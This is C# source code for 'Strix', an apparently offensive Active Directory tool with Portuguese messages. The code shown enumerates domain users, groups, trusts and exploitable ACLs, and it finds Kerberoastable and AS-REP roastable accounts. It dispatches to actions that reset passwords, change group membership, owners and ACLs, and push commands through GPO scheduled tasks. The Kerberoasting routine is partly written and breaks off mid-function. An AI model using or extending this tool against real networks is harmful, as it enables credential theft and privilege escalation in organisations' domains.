using System;
using System.IO;
using System.Threading;
using System.DirectoryServices;
using System.Security.Principal;
using System.Collections.Generic;
using System.IdentityModel.Tokens;
using System.Security.AccessControl;
using System.Text.RegularExpressions;
using System.DirectoryServices.ActiveDirectory;
using System.DirectoryServices.AccountManagement;

namespace Strix
{
    class Program
    {
        private static readonly Random Rnd = new Random();

        static void Main(string[] args)
        {
            Console.OutputEncoding = System.Text.Encoding.UTF8;

            if (args.Length == 0)
            {
                PrintBanner();
                return;
            }

            string action = args[0].ToLower();

            switch (action)
            {
                case "domaininfo":
                    GetDomainInfo();
                    break;
                case "dcs":
                    GetDomainControllers();
                    break;
                case "users":
                    EnumDomainUsers();
                    break;
                case "computers":
                    EnumDomainComputers();
                    break;
                case "groups":
                    EnumDomainGroups();
                    break;
                case "groupmembers":
                    if (args.Length > 1)
                        EnumGroupMembers(args[1]);
                    else
                        PrintColored("[-] Informe o grupo. Ex: Strix.exe groupmembers \"Domain Admins\"", ConsoleColor.Red);
                    break;
                case "trust":
                    GetDomainTrusts();
                    break;
                case "acls":
                    FindInterestingACLs();
                    break;
                case "foreign":
                    FindForeignPrincipals();
                    break;
                case "kerberoast":
                    FindKerberoastable();
                    break;
                case "roast":
                    Kerberoast(args);
                    break;
                case "asrep":
                    FindASREPRoastable();
                    break;
                case "rep":
                    ASRep(args);
                    break;
                case "delegations":
                    FindDelegations();
                    break;
                case "setpassword":
                    SetNewPassword(args);
                    break;
                case "addusergroup":
                    AddUserToGroup(args);
                    break;
                case "removeusergroup":
                    RemoveUserFromGroup(args);
                    break;
                case "setowner":
                    SetObjectOwner(args);
                    break;
                case "addacl":
                    AddACL(args);
                    break;
                case "removeacl":
                    RemoveACL(args);
                    break;
                case "gpos":
                    FindGPOs();
                    break;
                case "writeablegpos":
                    FindWriteableGPOs();
                    break;
                case "gpolinks":
                    FindGPOLinks();
                    break;
                case "gplinkpermissions":
                    FindGPLinkPermissions();
                    break;
                case "gpocreators":
                    FindGPOCreators();
                    break;
                case "gpocreate":
                    CreateGPO(args);
                    break;
                case "gpocreatelink":
                    CreateGPOLink(args);
                    break;
                case "gposcheduletask":
                    CreateGPOScheduledTask(args);
                    break;



                default:
                    PrintColored(String.Format("[-] Acao desconhecida: {0}", action), ConsoleColor.Red);
                    PrintBanner();
                    break;
            }
        }

        static void PrintBanner()
        {
            Console.ForegroundColor = ConsoleColor.Cyan;
            Console.WriteLine("==================================================");
            Console.WriteLine("        Strix -  ADSI based Tool                  ");
            Console.WriteLine("==================================================");
            Console.ResetColor();
            Console.WriteLine("Modos de uso disponiveis:");
            Console.WriteLine("  Core:");
            Console.WriteLine("    Strix.exe domaininfo");
            Console.WriteLine("    Strix.exe dcs");
            Console.WriteLine("    Strix.exe users");
            Console.WriteLine("    Strix.exe computers");
            Console.WriteLine("    Strix.exe groups");
            Console.WriteLine("    Strix.exe groupmembers \"Grupo\"");
            Console.WriteLine("    Strix.exe trust");
            Console.WriteLine("  ACLs & Relacionamentos:");
            Console.WriteLine("    Strix.exe acls        (ACEs perigosas explicitas)");
            Console.WriteLine("    Strix.exe foreign     (Foreign Principals em grupos)");
            Console.WriteLine("  Kerberos & Delegacoes:");
            Console.WriteLine("    Strix.exe kerberoast  (Contas alvo de Kerberoasting)");
            Console.WriteLine("    Strix.exe roast  (Realizar tentativa de Kerberoasting)");
            Console.WriteLine("    Strix.exe asrep       (Contas alvo de AS-REP Roasting)");
            Console.WriteLine("    Strix.exe rep       (Realizar tentativa de AS-REP Roasting)");
            Console.WriteLine("    Strix.exe delegations (Unconstrained, Constrained, RBCD)");
            Console.WriteLine("  Exploração de ACLs:");
            Console.WriteLine("    Strix.exe setpassword (Setar senha para uma conta)");
            Console.WriteLine("    Strix.exe addusergroup <usuario> <grupo> (Adicionar usuario a um grupo)");
            Console.WriteLine("    Strix.exe removeusergroup <usuario> <grupo> (Remover usuario de um grupo)");
            Console.WriteLine("    Strix.exe setowner <dn|objeto> <Novo Owner> (Setar Novo owner para um objeto)");
            Console.WriteLine("    Strix.exe addacl <Usuário alvo> <Usuário> <Permissão> (Adicionar permissão ACL)");
            Console.WriteLine("    Strix.exe removeacl <Usuário alvo> <Usuário> <Permissão> (Remover permissão ACL)");
            Console.WriteLine("  GPOs (Group Policies):");
            Console.WriteLine("    Strix.exe gpos          (Listar todas as GPOs)");
            Console.WriteLine("    Strix.exe writeablegpos (GPOs com permissoes nao-padrão)");
            Console.WriteLine("    Strix.exe gpolinks          (Enumerar onde as GPOs estão vinculadas)");
            Console.WriteLine("    Strix.exe gplinkpermissions (Enumerar quem pode vincular GPOs)");
            Console.WriteLine("    Strix.exe gpocreators       (Enumerar quem pode criar GPOs)");
            Console.WriteLine("    Strix.exe gpocreate <NomeDaGPO> <Dominio.local> (Criar uma GPO)");
            Console.WriteLine("    Strix.exe gpocreatelink <GPO> <Dominio.local> <domain|ou|site> <NomeOuDN>");
            Console.WriteLine("    Strix.exe gposcheduletask <GPO> \"<comando>\"");

        }

        private static void PrintColored(string text, ConsoleColor color)
        {
            Console.ForegroundColor = color;
            Console.WriteLine(text);
            Console.ResetColor();
        }

        public static void GetDomainInfo()
        {
            PrintColored("[*] Coletando informacoes basicas do dominio via RootDSE...", ConsoleColor.Yellow);
            try
            {
                using (DirectoryEntry rootDse = new DirectoryEntry("LDAP://RootDSE"))
                {
                    string defaultNamingContext = rootDse.Properties["defaultNamingContext"].Value != null ? rootDse.Properties["defaultNamingContext"].Value.ToString() : "";
                    string dnsHostName = rootDse.Properties["dnsHostName"].Value != null ? rootDse.Properties["dnsHostName"].Value.ToString() : "";

                    Console.WriteLine(String.Format("    [+] Contexto Padrao : {0}", defaultNamingContext));
                    Console.WriteLine(String.Format("    [+] DC Principal    : {0}", dnsHostName));

                    if (!string.IsNullOrEmpty(defaultNamingContext))
                    {
                        using (DirectoryEntry domainEntry = new DirectoryEntry(String.Format("LDAP://{0}", defaultNamingContext)))
                        {
                            byte[] sidBytes = (byte[])domainEntry.Properties["objectSid"].Value;
                            SecurityIdentifier sid = new SecurityIdentifier(sidBytes, 0);
                            Console.WriteLine(String.Format("    [+] Domain SID      : {0}", sid));
                        }
                    }
                }
            }
            catch (Exception ex)
            {
                PrintColored(String.Format("[-] Erro ao coletar info do dominio: {0}", ex.Message), ConsoleColor.Red);
            }
        }

        public static void GetDomainControllers()
        {
            PrintColored("[*] Enumerando Domain Controllers...", ConsoleColor.Yellow);
            try
            {
                using (DirectorySearcher searcher = new DirectorySearcher())
                {
                    searcher.Filter = "(&(objectCategory=computer)(userAccountControl:1.2.840.113556.1.4.803:=8192))";
                    searcher.PropertiesToLoad.Add("cn");
                    searcher.PropertiesToLoad.Add("dNSHostName");

                    int count = 0;
                    foreach (SearchResult result in searcher.FindAll())
                    {
                        string cn = result.Properties["cn"].Count > 0 ? result.Properties["cn"][0].ToString() : "N/A";
                        string dns = result.Properties["dNSHostName"].Count > 0 ? result.Properties["dNSHostName"][0].ToString() : "N/A";
                        Console.WriteLine(String.Format("    [+] DC Encontrado: {0} ({1})", cn, dns));
                        count++;
                    }
                    PrintColored(String.Format("[*] Total de DCs encontrados: {0}", count), ConsoleColor.DarkGray);
                }
            }
            catch (Exception ex)
            {
                PrintColored(String.Format("[-] Erro ao enumerar DCs: {0}", ex.Message), ConsoleColor.Red);
            }
        }

        public static void EnumDomainUsers()
        {
            PrintColored("[*] Executando enumeracao...", ConsoleColor.Yellow);
            try
            {
                using (DirectorySearcher searcher = new DirectorySearcher())
                {
                    searcher.Filter = "(&(objectCategory=person)(objectClass=user)(!(userAccountControl:1.2.840.113556.1.4.803:=2)))";
                    searcher.PropertiesToLoad.Add("sAMAccountName");
                    searcher.PropertiesToLoad.Add("description");

                    int count = 0;
                    foreach (SearchResult result in searcher.FindAll())
                    {
                        string sam = result.Properties["sAMAccountName"][0].ToString();
                        string desc = result.Properties["description"].Count > 0 ? result.Properties["description"][0].ToString() : "";

                        if (!string.IsNullOrEmpty(desc))
                            Console.WriteLine(String.Format("    [+] {0,-20} | Desc: {1}", sam, desc));
                        else
                            Console.WriteLine(String.Format("    [+] {0}", sam));

                        count++;
                    }
                    PrintColored(String.Format("[*] Total de usuarios ativos: {0}", count), ConsoleColor.DarkGray);
                }
            }
            catch (Exception ex)
            {
                PrintColored(String.Format("[-] Erro: {0}", ex.Message), ConsoleColor.Red);
            }
        }

        public static void EnumDomainComputers()
        {
            PrintColored("[*] Enumerando computadores do dominio...", ConsoleColor.Yellow);
            try
            {
                using (DirectorySearcher searcher = new DirectorySearcher())
                {
                    searcher.Filter = "(objectCategory=computer)";
                    searcher.PropertiesToLoad.Add("name");
                    searcher.PropertiesToLoad.Add("operatingSystem");

                    int count = 0;
                    foreach (SearchResult result in searcher.FindAll())
                    {
                        string name = result.Properties["name"][0].ToString();
                        string os = result.Properties["operatingSystem"].Count > 0 ? result.Properties["operatingSystem"][0].ToString() : "N/A";

                        Console.WriteLine(String.Format("    [+] Host: {0,-20} | OS: {1}", name, os));
                        count++;
                    }
                    PrintColored(String.Format("[*] Total de computadores: {0}", count), ConsoleColor.DarkGray);
                }
            }
            catch (Exception ex)
            {
                PrintColored(String.Format("[-] Erro: {0}", ex.Message), ConsoleColor.Red);
            }
        }

        public static void EnumDomainGroups()
        {
            PrintColored("[*] Enumerando grupos do dominio...", ConsoleColor.Yellow);
            try
            {
                using (DirectorySearcher searcher = new DirectorySearcher())
                {
                    searcher.Filter = "(objectCategory=group)";
                    searcher.PropertiesToLoad.Add("sAMAccountName");
                    searcher.PropertiesToLoad.Add("description");

                    int count = 0;
                    foreach (SearchResult result in searcher.FindAll())
                    {
                        string groupName = result.Properties["sAMAccountName"].Count > 0 ? result.Properties["sAMAccountName"][0].ToString() : "N/A";
                        string desc = result.Properties["description"].Count > 0 ? result.Properties["description"][0].ToString() : "";

                        if (!string.IsNullOrEmpty(desc))
                            Console.WriteLine(String.Format("    [+] {0,-25} | Desc: {1}", groupName, desc));
                        else
                            Console.WriteLine(String.Format("    [+] {0}", groupName));

                        count++;
                    }
                    PrintColored(String.Format("[*] Total de grupos: {0}", count), ConsoleColor.DarkGray);
                }
            }
            catch (Exception ex)
            {
                PrintColored(String.Format("[-] Erro ao enumerar grupos: {0}", ex.Message), ConsoleColor.Red);
            }
        }

        public static void EnumGroupMembers(string targetGroup)
        {
            PrintColored(String.Format("[*] Buscando membros do grupo: {0}", targetGroup), ConsoleColor.Yellow);
            try
            {
                using (DirectorySearcher searcher = new DirectorySearcher())
                {
                    searcher.Filter = String.Format("(&(objectCategory=group)(sAMAccountName={0}))", targetGroup);
                    searcher.PropertiesToLoad.Add("distinguishedName");

                    SearchResult result = searcher.FindOne();
                    if (result == null)
                    {
                        PrintColored("    [-] Grupo nao encontrado.", ConsoleColor.Red);
                        return;
                    }

                    DirectoryEntry groupEntry = result.GetDirectoryEntry();
                    if (groupEntry.Properties["member"].Count == 0)
                    {
                        PrintColored("    [+] O grupo esta vazio.", ConsoleColor.Cyan);
                        return;
                    }

                    int count = 0;
                    foreach (var memberDn in groupEntry.Properties["member"])
                    {
                        string memberName = ResolveDnToSamAccountName(memberDn.ToString());
                        Console.WriteLine(String.Format("    ├── {0} ({1})", memberName, memberDn.ToString()));
                        count++;
                    }
                    PrintColored(String.Format("[*] Total de membros no grupo '{0}': {1}", targetGroup, count), ConsoleColor.DarkGray);
                }
            }
            catch (Exception ex)
            {
                PrintColored(String.Format("[-] Erro ao buscar membros: {0}", ex.Message), ConsoleColor.Red);
            }
        }

        private static string ResolveDnToSamAccountName(string distinguishedName)
        {
            try
            {
                using (DirectoryEntry memberEntry = new DirectoryEntry(String.Format("LDAP://{0}", distinguishedName)))
                {
                    if (memberEntry.Properties["sAMAccountName"].Value != null)
                    {
                        return memberEntry.Properties["sAMAccountName"].Value.ToString();
                    }
                }
            }
            catch { }
            return distinguishedName;
        }

        public static void GetDomainTrusts()
        {
            PrintColored("[*] Mapeando relacoes de confianca (Domain Trusts)...", ConsoleColor.Yellow);
            try
            {
                using (DirectorySearcher searcher = new DirectorySearcher())
                {
                    searcher.Filter = "(objectClass=trustedDomain)";
                    searcher.PropertiesToLoad.Add("name");

                    SearchResultCollection results = searcher.FindAll();
                    if (results.Count == 0)
                    {
                        PrintColored("    [+] Nenhuma relacao de confianca externa encontrada.", ConsoleColor.Cyan);
                    }
                    else
                    {
                        foreach (SearchResult result in results)
                        {
                            string trustName = result.Properties["name"].Count > 0 ? result.Properties["name"][0].ToString() : "N/A";
                            Console.WriteLine(String.Format("    [+] Trust Detectado: {0}", trustName));
                        }
                    }
                }
            }
            catch (Exception ex)
            {
                PrintColored(String.Format("[-] Erro ao mapear trusts: {0}", ex.Message), ConsoleColor.Red);
            }
        }

        public static void FindInterestingACLs()
        {
            PrintColored("[*] Analisando DACLs explicitas em busca de caminhos reais de escalonamento...", ConsoleColor.Yellow);
        
            try
            {
                string currentDomainSid = GetCurrentDomainSid();
        
                using (DirectorySearcher searcher = new DirectorySearcher())
                {
                    searcher.Filter = "(|(objectCategory=person)(objectCategory=computer)(objectCategory=group))";
                    searcher.PropertiesToLoad.Add("sAMAccountName");
                    searcher.PropertiesToLoad.Add("objectSid");
                    searcher.PropertiesToLoad.Add("objectClass");
                    searcher.PageSize = 250;
        
                    int findings = 0;
                    Guid forceChangePasswordGuid = new Guid("00299570-246d-11d0-a768-00aa006e0529");
        
                    foreach (SearchResult result in searcher.FindAll())
                    {
                        try
                        {
                            string targetName = result.Properties["sAMAccountName"].Count > 0
                                ? result.Properties["sAMAccountName"][0].ToString()
                                : "N/A";
        
                            string targetSid = "";
        
                            if (result.Properties["objectSid"].Count > 0)
                            {
                                byte[] targetSidBytes = (byte[])result.Properties["objectSid"][0];
                                targetSid = new SecurityIdentifier(targetSidBytes, 0).Value;
                            }
        
                            bool isGroup = result.Properties["objectClass"].Contains("group");
        
                            DirectoryEntry entry = result.GetDirectoryEntry();
        
                            AuthorizationRuleCollection rules = entry.ObjectSecurity.GetAccessRules(
                                true, true, typeof(SecurityIdentifier));
        
                            foreach (AuthorizationRule rule in rules)
                            {
                                ActiveDirectoryAccessRule adRule = rule as ActiveDirectoryAccessRule;
        
                                if (adRule == null)
                                    continue;
        
                                if (adRule.IsInherited)
                                    continue;
        
                                if (adRule.AccessControlType != AccessControlType.Allow)
                                    continue;
        
                                string rights = adRule.ActiveDirectoryRights.ToString();
        
                                string accessorSid = adRule.IdentityReference.Value;
                                string accessorName = ResolveSidToName(accessorSid);
        
                                if (accessorName != null &&
                                    (accessorName.Contains("Exchange Trusted Subsystem") ||
                                     accessorName.Contains("Organization Management")))
                                    continue;
        
                                if (accessorSid == targetSid || accessorSid == "S-1-5-10")
                                    continue;
        
                                if (accessorSid == "S-1-5-18" ||
                                    accessorSid == "S-1-5-32-544" ||
                                    accessorSid.EndsWith("-512") ||
                                    accessorSid.EndsWith("-519") ||
                                    accessorSid.EndsWith("-518") ||
                                    accessorSid.EndsWith("-544") ||
                                    accessorSid.EndsWith("-548"))
                                {
                                    continue;
                                }
                                
                                if ((adRule.ActiveDirectoryRights & ActiveDirectoryRights.ExtendedRight) != 0 &&
                                    adRule.ObjectType == forceChangePasswordGuid)
                                {
                                    Console.WriteLine(String.Format(
                                        "    [!] ACL Perigosa Explicita! Alvo: {0} <-- Permissao: [ForceChangePassword] concedida para: {1} ({2})",
                                        targetName, accessorName, accessorSid));
                                
                                    findings++;
                                }
                                
                                if (adRule.ActiveDirectoryRights == ActiveDirectoryRights.ExtendedRight &&
                                    adRule.ObjectType == Guid.Empty)
                                {
                                    Console.WriteLine(String.Format(
                                        "    [!] ACL Perigosa Explicita! Alvo: {0} <-- Permissao: [AllExtendedRights] concedida para: {1} ({2})",
                                        targetName, accessorName, accessorSid));
                                
                                    findings++;
                                }
                                
                                bool isDangerous =
                                    rights.Contains("GenericAll") ||
                                    rights.Contains("GenericWrite") ||
                                    rights.Contains("WriteDacl") ||
                                    rights.Contains("WriteOwner") ||
                                    (rights.Contains("Self") && rights.Contains("WriteProperty") && !isGroup);
        
                                if (isDangerous)
                                {
                                    string msg = String.Format(
                                        "    [!] ACL Perigosa Explicita! Alvo: {0} <-- Permissao: [{1}] concedida para: {2} ({3})",
                                        targetName, rights, accessorName, accessorSid);
        
                                    Console.WriteLine(msg);
                                    findings++;
                                }
        
                                if (isGroup)
                                {
                                    Guid memberGuid = new Guid("bf9679c0-0de6-11d0-a285-00aa003049e2");
        
                                    bool memberAttribute = adRule.ObjectType == memberGuid;
                                    bool unrestricted = adRule.ObjectType == Guid.Empty;
        
                                    if ((adRule.ActiveDirectoryRights & ActiveDirectoryRights.Self) != 0 &&
                                        memberAttribute)
                                    {
                                        Console.WriteLine(String.Format(
                                            "    [!] ACL Perigosa Explicita! Alvo: {0} <-- Permissao: [AddSelf] concedida para: {1} ({2})",
                                            targetName, accessorName, accessorSid));
        
                                        findings++;
                                    }

                                    bool hasBroadWrite =
                                        rights.Contains("GenericAll") ||
                                        rights.Contains("GenericWrite");
        
                                    if (!hasBroadWrite &&
                                        (adRule.ActiveDirectoryRights & ActiveDirectoryRights.WriteProperty) != 0 &&
                                        (memberAttribute || unrestricted))
                                    {
                                        string permission = unrestricted
                                            ? "Write Members / WriteProperty geral"
                                            : "Write Members";
        
                                        Console.WriteLine(String.Format(
                                            "    [!] ACL Perigosa Explicita! Alvo: {0} <-- Permissao: [{1}] concedida para: {2} ({3})",
                                            targetName, permission, accessorName, accessorSid));
        
                                        findings++;
                                    }
                                }
                            }
        
                            SecurityIdentifier ownerSid = entry.ObjectSecurity.GetOwner(
                                typeof(SecurityIdentifier)) as SecurityIdentifier;
        
                            if (ownerSid != null && ownerSid.Value != targetSid)
                            {
                                bool hasOwnerRightsAce = false;
                                bool hasExplicitWriteDacl = false;
        
                                foreach (AuthorizationRule ownerRule in rules)
                                {
                                    ActiveDirectoryAccessRule ownerAdRule =
                                        ownerRule as ActiveDirectoryAccessRule;
        
                                    if (ownerAdRule == null)
                                        continue;
        
                                    string ruleSid = ownerAdRule.IdentityReference.Value;
        
                                    if (ruleSid == "S-1-3-4")
                                        hasOwnerRightsAce = true;
        
                                    if (!ownerAdRule.IsInherited &&
                                        ownerAdRule.AccessControlType == AccessControlType.Allow &&
                                        ruleSid == ownerSid.Value &&
                                        (ownerAdRule.ActiveDirectoryRights & ActiveDirectoryRights.WriteDacl) != 0)
                                    {
                                        hasExplicitWriteDacl = true;
                                    }
                                }
        
                                string ownerName = ResolveSidToName(ownerSid.Value);
        
                                bool privilegedOwner =
                                    ownerSid.Value == "S-1-5-18" ||
                                    ownerSid.Value == "S-1-5-32-544" ||
                                    ownerSid.Value.EndsWith("-512") ||
                                    ownerSid.Value.EndsWith("-519") ||
                                    ownerSid.Value.EndsWith("-518") ||
                                    ownerSid.Value.EndsWith("-544") ||
                                    ownerSid.Value.EndsWith("-548") ||
                                    (ownerName != null &&
                                     (ownerName.Contains("Exchange Trusted Subsystem") ||
                                      ownerName.Contains("Organization Management")));

                                bool isHealthMailbox = targetName.StartsWith(
                                    "HealthMailbox", StringComparison.OrdinalIgnoreCase);
                                if (!isHealthMailbox && !privilegedOwner && ownerName != null)
                                {
                                    Console.WriteLine(String.Format(
                                        "    [!] ACL Implicita! Alvo: {0} <-- Permissao: [Owns] concedida para: {1} ({2})",
                                        targetName, ownerName, ownerSid.Value));
                                
                                    findings++;
                                }
                                
                                if (!isHealthMailbox &&
                                    !hasOwnerRightsAce &&
                                    !hasExplicitWriteDacl &&
                                    !privilegedOwner &&
                                    ownerName != null)
                                {
                                    Console.WriteLine(String.Format(
                                        "    [!] ACL Implicita! Alvo: {0} <-- Permissao: [WriteDacl] concedida para: {1} ({2}) (Owner)",
                                        targetName, ownerName, ownerSid.Value));
        
                                    findings++;
                                }
                            }
        
                            entry.Dispose();
                        }
                        catch { }
                    }
        
                    PrintColored(
                        String.Format("[*] Varredura finalizada. ACLs explicitas e nao-privilegiadas: {0} encontradas.", findings),
                        ConsoleColor.DarkGray);
                }
            }
            catch (Exception ex)
            {
                PrintColored(String.Format("[-] Erro ao varrer ACLs: {0}", ex.Message), ConsoleColor.Red);
            }
        }


        public static void FindForeignPrincipals()
        {
            PrintColored("[*] Enumerando Foreign Principals...", ConsoleColor.Yellow);
            try
            {
                using (DirectorySearcher searcher = new DirectorySearcher())
                {
                    searcher.Filter = "(objectCategory=group)";
                    searcher.PropertiesToLoad.Add("sAMAccountName");
                    searcher.PropertiesToLoad.Add("member");

                    string currentDomainSid = GetCurrentDomainSid();
                    int foreignCount = 0;

                    foreach (SearchResult result in searcher.FindAll())
                    {
                        string groupName = result.Properties["sAMAccountName"][0].ToString();
                        DirectoryEntry groupEntry = result.GetDirectoryEntry();

                        foreach (var memberDn in groupEntry.Properties["member"])
                        {
                            string memberDnStr = memberDn.ToString();
                            string memberSid = ResolveDnToSid(memberDnStr);

                            if (!string.IsNullOrEmpty(memberSid) && !string.IsNullOrEmpty(currentDomainSid))
                            {
                                if (!memberSid.StartsWith(currentDomainSid))
                                {
                                    string msg = String.Format("    [!] Foreign Principal detectado no grupo '{0}': {1} (SID: {2})",
                                        groupName, memberDnStr, memberSid);

                                    Console.WriteLine(msg);
                                    foreignCount++;
                                }
                            }
                        }
                    }
                    PrintColored(String.Format("[*] Varredura concluida. Total de Foreign Principals: {0}", foreignCount), ConsoleColor.DarkGray);
                }
            }
            catch (Exception ex)
            {
                PrintColored(String.Format("[-] Erro ao buscar Foreign Principals: {0}", ex.Message), ConsoleColor.Red);
            }
        }

        public static void FindKerberoastable()
        {
            PrintColored("[*] Buscando contas alvo de Kerberoasting (SPN configurado)...", ConsoleColor.Yellow);
            try
            {
                using (DirectorySearcher searcher = new DirectorySearcher())
                {
                    searcher.Filter = "(&(objectCategory=person)(objectClass=user)(servicePrincipalName=*)(!(userAccountControl:1.2.840.113556.1.4.803:=2)))";
                    searcher.PropertiesToLoad.Add("sAMAccountName");
                    searcher.PropertiesToLoad.Add("servicePrincipalName");

                    int count = 0;
                    foreach (SearchResult result in searcher.FindAll())
                    {
                        string sam = result.Properties["sAMAccountName"][0].ToString();
                        string spns = "";
                        foreach (var spn in result.Properties["servicePrincipalName"])
                        {
                            spns += spn.ToString() + " ";
                        }

                        Console.WriteLine(String.Format("    [!] Kerberoastable User: {0}", sam));
                        Console.WriteLine(String.Format("        └── SPNs: {0}", spns.Trim()));
                        count++;
                    }
                    PrintColored(String.Format("[*] Total de contas Kerberoastable encontradas: {0}", count), ConsoleColor.DarkGray);
                }
            }
            catch (Exception ex)
            {
                PrintColored(String.Format("[-] Erro ao buscar alvos Kerberoast: {0}", ex.Message), ConsoleColor.Red);
            }
        }

        public static void Kerberoast(string[] args)
                        {
                            Dictionary<string, string> arguments = new Dictionary<string, string>(StringComparer.OrdinalIgnoreCase);
                            int startIdx = (args != null && args.Length > 0 && args[0].Equals("kerberoast", StringComparison.OrdinalIgnoreCase)) ? 1 : 0;
                            if (args != null)
                            {
                                for (int i = startIdx; i < args.Length; i++)
                                {
                                    string arg = args[i];
                                    if (string.IsNullOrEmpty(arg) || !arg.StartsWith("/")) continue;
                                    int sep = arg.IndexOf(':');
                                    if (sep == -1) arguments[arg.ToLower()] = "True";
                                    else arguments[arg.Substring(0, sep).ToLower()] = arg.Substring(sep + 1).Trim('"');
                                }
                            }

                            string user = arguments.ContainsKey("/user") ? arguments["/user"] : "";
                            bool all = arguments.ContainsKey("/all");
                            List<string> users = null;

                    if (arguments.ContainsKey("/users"))
                    {
                        users = new List<string>();
                        string raw = arguments["/users"];
                        if (File.Exists(raw))
                        {
                            foreach (string line in File.ReadAllLines(raw))
                                if (!string.IsNullOrEmpty(line.Trim())) users.Add(line.Trim());
                        }
                        else
                        {
                            foreach (string u in raw.Split(','))
                                if (!string.IsNullOrEmpty(u.Trim())) users.Add(u.Trim());
                        }
                    }

                    else if (!string.IsNullOrEmpty(user))
                    {
                        users = new List<string>();
                        users.Add(user);
                    }

                    if (arguments.ContainsKey("/help") || arguments.Count == 0)
                    {
                        ShowRoastHelp();
                        return;
                    }
                    if (arguments.ContainsKey("/users") && users.Count == 0)
                    {
                        Console.WriteLine("[X] Nenhum usuario informado em /users.");
                        return;
                    }

                    int selectionCount = (all ? 1 : 0) +
                                         (arguments.ContainsKey("/user") ? 1 : 0) +
                                         (arguments.ContainsKey("/users") ? 1 : 0);

                    if (selectionCount != 1)
                    {
                        Console.WriteLine("[X] Especifique um alvo: /all, /user ou /users.");
                        Console.WriteLine("[*] Utilize /help para consultar os parametros.");
                        return;
                    }

                    string ou = arguments.ContainsKey("/ou") ? arguments["/ou"] : "";
                    string domain = arguments.ContainsKey("/domain") ? arguments["/domain"] : "";
                    string dc = arguments.ContainsKey("/dc") ? arguments["/dc"] : "";
                    string ldapFilter = arguments.ContainsKey("/ldapfilter") ? arguments["/ldapfilter"].Trim('"').Trim('\'') : "";
                    string outFile = arguments.ContainsKey("/outfile") ? arguments["/outfile"] : "";
                    bool simpleOutput = arguments.ContainsKey("/simple");
                    bool listOnly = arguments.ContainsKey("/stats");
                    bool ldaps = arguments.ContainsKey("/ldaps");
                    int resultLimit = arguments.ContainsKey("/resultlimit") ? Convert.ToInt32(arguments["/resultlimit"]) : 0;
                    int delay = 0;
                    System.Net.NetworkCredential cred = null;

                    if (arguments.ContainsKey("/delay"))
                    {
                        if (arguments["/delay"] == "True" ||
                            !Int32.TryParse(arguments["/delay"], out delay) || delay < 0)
                        {
                            Console.WriteLine("[X] Informe um valor valido para /delay. Exemplo: /delay:1000");
                            return;
                        }
                    
                        if (delay > 0 && delay < 100)
                        {
                            Console.WriteLine("[!] AVISO: /delay e em milissegundos. Use um valor >= 100.");
                            return;
                        }
                    }

                    if (arguments.ContainsKey("/creduser"))
                    {
                        if (arguments["/creduser"].IndexOf('\\') == -1)
                        {
                            Console.WriteLine("\r\n[X] /creduser deve estar no formato dominio\\usuario\r\n");
                            return;
                        }
                        if (!arguments.ContainsKey("/credpassword"))
                        {
                            Console.WriteLine("\r\n[X] /credpassword e obrigatorio quando /creduser e usado\r\n");
                            return;
                        }
                        string[] parts = arguments["/creduser"].Split('\\');
                        cred = new System.Net.NetworkCredential(parts[1], arguments["/credpassword"], parts[0]);
                    }

                    if (string.IsNullOrEmpty(domain))
                    {
                        try
                        {
                            domain = System.DirectoryServices.ActiveDirectory.Domain.GetCurrentDomain().Name;
                        }
                        catch (Exception ex)
                        {
                            Console.WriteLine("[X] Nao foi possivel detectar o dominio atual: " + ex.Message);
                            Console.WriteLine("[X] Especifique manualmente com /domain:<dominio>");
                            return;
                        }
                    }

                    Console.WriteLine("[*] Dominio alvo         : " + domain);
                    if (!string.IsNullOrEmpty(dc)) Console.WriteLine("[*] DC                   : " + dc);
                    if (users != null) Console.WriteLine("[*] Usuarios alvo        : " + string.Join(", ", users.ToArray()));
                    if (!string.IsNullOrEmpty(ou)) Console.WriteLine("[*] OU                   : " + ou);
                    Console.WriteLine();


                    Func<string, string> escapeLdap = delegate(string input)
                    {
                        return input.Replace("\\", "\\5c").Replace("*", "\\2a").Replace("(", "\\28").Replace(")", "\\29").Replace("\0", "\\00");
                    };

                    Func<SearchResult, string, string> getProp = delegate(SearchResult r, string name)
                    {
                        if (r.Properties.Contains(name) && r.Properties[name].Count > 0) return r.Properties[name][0].ToString();
                        return "";
                    };

                    Func<SearchResult, string, int> getPropInt = delegate(SearchResult r, string name)
                    {
                        if (r.Properties.Contains(name) && r.Properties[name].Count > 0) return Convert.ToInt32(r.Properties[name][0]);
                        return 0;
                    };

                    Func<SearchResult, string, long> getPropLong = delegate(SearchResult r, string name)
                    {
                        if (r.Properties.Contains(name) && r.Properties[name].Count > 0)
                        {
                            object val = r.Properties[name][0];
                            if (val is long) return (long)val;
                            return Convert.ToInt64(val);
                        }
                        return 0;
                    };


                    Func<byte[], int[], Dictionary<string, object>> asn1Read = null;
                    asn1Read = delegate(byte[] buffer, int[] offsetRef)
                    {
                        int offset = offsetRef[0];
                        byte tag = buffer[offset++];
                        bool constructed = (tag & 0x20) != 0;

                        int length = buffer[offset++];
                        if ((length & 0x80) != 0)
                        {
                            int numBytes = length & 0x7F;
                            length = 0;
                            for (int i = 0; i < numBytes; i++) length = (length << 8) | buffer[offset++];
                        }

                        byte[] content = new byte[length];
                        Array.Copy(buffer, offset, content, 0, length);

                        List<Dictionary<string, object>> children = new List<Dictionary<string, object>>();
                        if (constructed)
                        {
                            int childEnd = offset + length;
                            int[] childOffsetRef = new int[] { offset };
                            while (childOffsetRef[0] < childEnd) children.Add(asn1Read(buffer, childOffsetRef));
                        }

                        offset += length;
                        offsetRef[0] = offset;

                        Dictionary<string, object> node = new Dictionary<string, object>();
                        node["found"] = true;
                        node["tag"] = tag;
                        node["constructed"] = constructed;
                        node["content"] = content;
                        node["children"] = children;
                        return node;
                    };

                    Func<byte[], int[], int> asn1ChildCount = delegate(byte[] buffer, int[] offsetRef)
                    {
                        Dictionary<string, object> n = asn1Read(buffer, offsetRef);
                        return ((List<Dictionary<string, object>>)n["children"]).Count;
                    };

                    Func<Dictionary<string, object>, int, Dictionary<string, object>> asn1GetContext = delegate(Dictionary<string, object> node, int tagNumber)
                    {
                        List<Dictionary<string, object>> children = (List<Dictionary<string, object>>)node["children"];
                        foreach (Dictionary<string, object> child in children)
                        {
                            bool constructed = (bool)child["constructed"];
                            byte tag = (byte)child["tag"];
                            if (constructed && (tag & 0xC0) == 0x80 && (tag & 0x1F) == tagNumber)
                                return child;
                        }
                        Dictionary<string, object> notFound = new Dictionary<string, object>();
                        notFound["found"] = false;
                        notFound["children"] = new List<Dictionary<string, object>>();
                        return notFound;
                    };

                    const int AES_FLAGS = 0x10 | 0x20;
                    const int UAC_DONT_REQUIRE_PREAUTH = 0x400000;

